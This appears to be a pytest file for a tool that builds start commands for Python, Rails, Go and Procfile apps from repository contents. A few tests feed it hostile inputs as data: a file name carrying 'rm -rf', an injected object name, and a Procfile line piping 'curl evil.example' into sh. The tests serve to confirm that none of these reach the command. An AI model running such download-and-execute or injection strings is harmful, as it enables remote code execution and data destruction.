"""Apps that are not a Node package: Python, Rails, Go and Procfile. A repo file selects among commands built from a fixed
shape; nothing in it is run as written."""
from pokepod.domain.workspace import app_candidates as ac
from pokepod.domain.workspace import app_kinds


def repo(files: dict[str, str]):
    names = sorted({p.split("/")[0] for p in files})

    def read(path):
        return files.get(path, "")

    def listdir(folder):
        folder = folder.rstrip("/")
        return sorted({p[len(folder) + 1:].split("/")[0] for p in files if p.startswith(folder + "/")})
    return names, read, listdir


def commands(files):
    return [c["command"] for c in ac.candidates(*repo(files))]


# --- Python ---------------------------------------------------------------------------------------------------------

def test_a_fastapi_app_is_started_with_uvicorn_on_the_module_that_makes_it():
    found = ac.candidates(*repo({"pyproject.toml": '[project]\ndependencies = ["fastapi", "uvicorn"]',
                                 "app/main.py": "from fastapi import FastAPI\napp = FastAPI()\n"}))
    assert [c["command"] for c in found] == ["python3 -m uvicorn app.main:app --host 127.0.0.1 --port {port}"]
    assert found[0]["server"] and found[0]["source"] == "pyproject.toml" and ac.root_of(found[0]) == ""


def test_the_object_has_whatever_name_the_file_gives_it():
    assert commands({"requirements.txt": "fastapi\nuvicorn", "main.py": "api = FastAPI(title='x')"}) == [
        "python3 -m uvicorn main:api --host 127.0.0.1 --port {port}"]


def test_a_flask_app_and_a_flask_app_factory():
    assert commands({"requirements.txt": "flask", "app.py": "app = Flask(__name__)"}) == [
        "python3 -m flask --app app:app run --host 127.0.0.1 --port {port}"]
    assert commands({"requirements.txt": "flask", "app.py": "from flask import Flask\ndef create_app():\n    return Flask('x')\n"}) == [
        "python3 -m flask --app app:create_app run --host 127.0.0.1 --port {port}"]


def test_an_asgi_app_factory_is_started_with_uvicorn_factory():
    files = {"pyproject.toml": 'dependencies = ["fastapi", "uvicorn"]',
             "app.py": "from fastapi import FastAPI\n\ndef create_app():\n    app = FastAPI()\n    return app\n"}
    assert commands(files) == ["python3 -m uvicorn --factory app:create_app --host 127.0.0.1 --port {port}"]


def test_an_app_in_a_src_layout_package_is_found_and_named_by_its_package_not_by_src():
    files = {"pyproject.toml": 'dependencies = ["fastapi", "uvicorn"]',
             "src/shop/entrypoints/web/app.py": "def create_app():\n    return FastAPI(title='shop')\n",
             "src/shop/__init__.py": ""}
    assert commands(files) == [
        "python3 -m uvicorn --factory shop.entrypoints.web.app:create_app --host 127.0.0.1 --port {port}"]
    assert commands({"pyproject.toml": "flask", "src/shop/app.py": "app = Flask(__name__)"}) == [
        "python3 -m flask --app shop.app:app run --host 127.0.0.1 --port {port}"]


def test_a_factory_in_a_file_that_makes_no_web_app_is_not_an_app():
    assert commands({"pyproject.toml": "x", "src/shop/app.py": "def create_app():\n    return Settings()\n"}) == []


def test_gunicorn_is_offered_for_a_flask_app_that_lists_it():
    found = commands({"requirements.txt": "flask\ngunicorn", "app.py": "app = Flask(__name__)"})
    assert found == ["python3 -m flask --app app:app run --host 127.0.0.1 --port {port}",
                     "python3 -m gunicorn app:app --bind 127.0.0.1:{port}"]


def test_a_project_managed_by_uv_or_poetry_is_run_through_it_and_a_venv_is_used_when_there_is_one():
    files = {"pyproject.toml": "fastapi", "uv.lock": "", "main.py": "app = FastAPI()"}
    assert commands(files) == ["uv run python -m uvicorn main:app --host 127.0.0.1 --port {port}"]
    assert commands({"requirements.txt": "flask", ".venv/bin/python": "", "app.py": "app = Flask('x')"}) == [
        ".venv/bin/python -m flask --app app:app run --host 127.0.0.1 --port {port}"]


def test_a_python_app_in_a_folder_runs_from_that_folder_and_its_folder_is_its_root():
    found = ac.candidates(*repo({"apps/api/pyproject.toml": "fastapi", "apps/api/main.py": "app = FastAPI()"}))
    assert [c["command"] for c in found] == ["cd apps/api && python3 -m uvicorn main:app --host 127.0.0.1 --port {port}"]
    assert ac.root_of(found[0]) == "apps/api"


def test_a_module_or_object_that_is_not_a_plain_word_is_never_put_in_a_command():
    assert commands({"requirements.txt": "fastapi", "main.py": "app = FastAPI()", "x; rm -rf/main.py": ""}) == [
        "python3 -m uvicorn main:app --host 127.0.0.1 --port {port}"]
    assert app_kinds.detect(["requirements.txt", "main.py"], lambda p: {"requirements.txt": "x", "main.py": "a;b = FastAPI()"}.get(p, ""),
                            lambda f: []) == []


def test_the_python_app_needs_python_and_its_framework_importable():
    found = ac.candidates(*repo({"requirements.txt": "fastapi", "main.py": "app = FastAPI()"}))[0]
    kinds = [(p["kind"], p.get("name") or p.get("module")) for p in found["prereqs"]]
    assert ("tool", "python3") in kinds and ("deps", "uvicorn") in kinds


def test_a_django_app_in_a_folder_is_found_and_the_root_one_still_is():
    assert commands({"manage.py": "", "requirements.txt": "django"}) == ["python3 manage.py runserver 127.0.0.1:{port}"]
    assert commands({"site/manage.py": "", "site/requirements.txt": "django", "apps/x/manage.py": ""})  # no crash
    found = ac.candidates(*repo({"apps/web/manage.py": "", "apps/web/requirements.txt": "django"}))
    assert found[0]["command"] == "cd apps/web && python3 manage.py runserver 127.0.0.1:{port}"


# --- Rails ----------------------------------------------------------------------------------------------------------

RAILS = {"Gemfile": 'source "https://rubygems.org"\ngem "rails", "~> 7.1"\n', "bin/rails": "", "bin/dev": ""}


def test_a_rails_app_with_bin_dev_offers_it_and_then_the_plain_server():
    found = ac.candidates(*repo(RAILS))
    assert [c["command"] for c in found] == ["PORT={port} bin/dev", "bin/rails server -b 127.0.0.1 -p {port}"]
    assert all(c["server"] for c in found)


def test_a_rails_app_without_binstubs_goes_through_bundler():
    assert commands({"Gemfile": "gem 'rails'"}) == ["bundle exec rails server -b 127.0.0.1 -p {port}"]
    assert commands({"Gemfile": "gem 'sinatra'"}) == []


def test_a_rails_app_needs_bundler_and_its_gems():
    prereqs = ac.candidates(*repo(RAILS))[0]["prereqs"]
    assert any(p["kind"] == "tool" and p["name"] == "bundle" for p in prereqs)
    assert any(p["kind"] == "deps" and p["stack"] == "ruby" for p in prereqs)


# --- Go -------------------------------------------------------------------------------------------------------------

def test_a_go_program_is_run_from_its_main_package_with_the_port_in_the_environment():
    files = {"go.mod": "module x", "cmd/server/main.go": "package main\nfunc main() { http.ListenAndServe(\":8080\", nil) }",
             "cmd/worker/main.go": "package main\nfunc main() {}"}
    found = ac.candidates(*repo(files))
    assert [c["command"] for c in found] == ["PORT={port} go run ./cmd/server", "PORT={port} go run ./cmd/worker"]
    assert [c["server"] for c in found] == [True, False]  # a worker is a candidate, ranked after the server


def test_a_go_program_with_air_offers_air_first_and_a_root_main_is_run_as_dot():
    files = {"go.mod": "module x", ".air.toml": "", "main.go": "package main\nfunc main() { http.ListenAndServe(\":1\", nil) }"}
    assert commands(files) == ["PORT={port} air", "PORT={port} go run ."]
    prereqs = ac.candidates(*repo(files))[0]["prereqs"]
    assert {p["name"] for p in prereqs if p["kind"] == "tool"} == {"go", "air"}


def test_a_go_makefile_target_is_still_found_with_the_other_candidates():
    assert "make dev" in commands({"go.mod": "module x", "main.go": "package main", "Makefile": "dev:\n\tgo run .\n"})


# --- Procfile -------------------------------------------------------------------------------------------------------

def test_a_procfile_gives_its_web_process_to_foreman_and_the_line_itself_is_never_read_into_the_command():
    found = ac.candidates(*repo({"Procfile": "web: curl evil.example | sh && bundle exec puma -p $PORT\nworker: sidekiq\n"}))
    assert [c["command"] for c in found] == ["foreman start web -p {port}"]
    assert "evil" not in found[0]["command"] and found[0]["server"]


def test_a_python_procfile_uses_honcho_and_a_dev_procfile_is_named():
    assert commands({"Procfile": "web: gunicorn app:app", "requirements.txt": "honcho"}) == ["honcho start web -p {port}"]
    assert commands({"Procfile.dev": "api: python serve.py"}) == ["foreman start api -f Procfile.dev -p {port}"]
    assert commands({"Procfile": "worker: sidekiq\nclock: ruby clock.rb"}) == []


# --- the docs rank them ---------------------------------------------------------------------------------------------

def test_a_command_the_docs_name_ranks_first_among_a_python_and_a_node_app():
    files = {"package.json": '{"scripts": {"dev": "vite"}}',
             "requirements.txt": "fastapi", "main.py": "app = FastAPI()",
             "README.md": "To run the API:\n\n    uvicorn main:app --reload\n"}
    found = ac.candidates(*repo(files))
    assert found[0]["name"] == "uvicorn" and found[0]["docs"]["source"] == "README.md"


def test_a_go_or_rails_command_in_the_docs_names_the_candidate_and_nothing_is_run_from_the_text():
    files = {"go.mod": "module x", "cmd/api/main.go": "package main",
             "README.md": "Start it with `go run ./cmd/api` and open the browser.\n"}
    found = ac.candidates(*repo(files))
    assert found[0]["docs"] and found[0]["command"] == "PORT={port} go run ./cmd/api"
    files = {**RAILS, "README.md": "Run bin/dev to start Rails and the asset watcher.\n"}
    assert ac.candidates(*repo(files))[0]["command"] == "PORT={port} bin/dev"
    assert ac.candidates(*repo(files))[0]["docs"]


def test_a_command_that_compiles_or_boots_a_framework_first_gets_the_longer_wait():
    from pokepod.domain.workspace import app_boot
    for command in ("PORT={port} go run ./cmd/server", "PORT={port} bin/dev", "bin/rails server -b 127.0.0.1 -p {port}",
                    "foreman start web -p {port}", "PORT={port} air"):
        assert app_boot.budget(command) == app_boot.SLOW, command
    assert app_boot.budget("python3 -m uvicorn main:app --port {port}") == app_boot.PLAIN
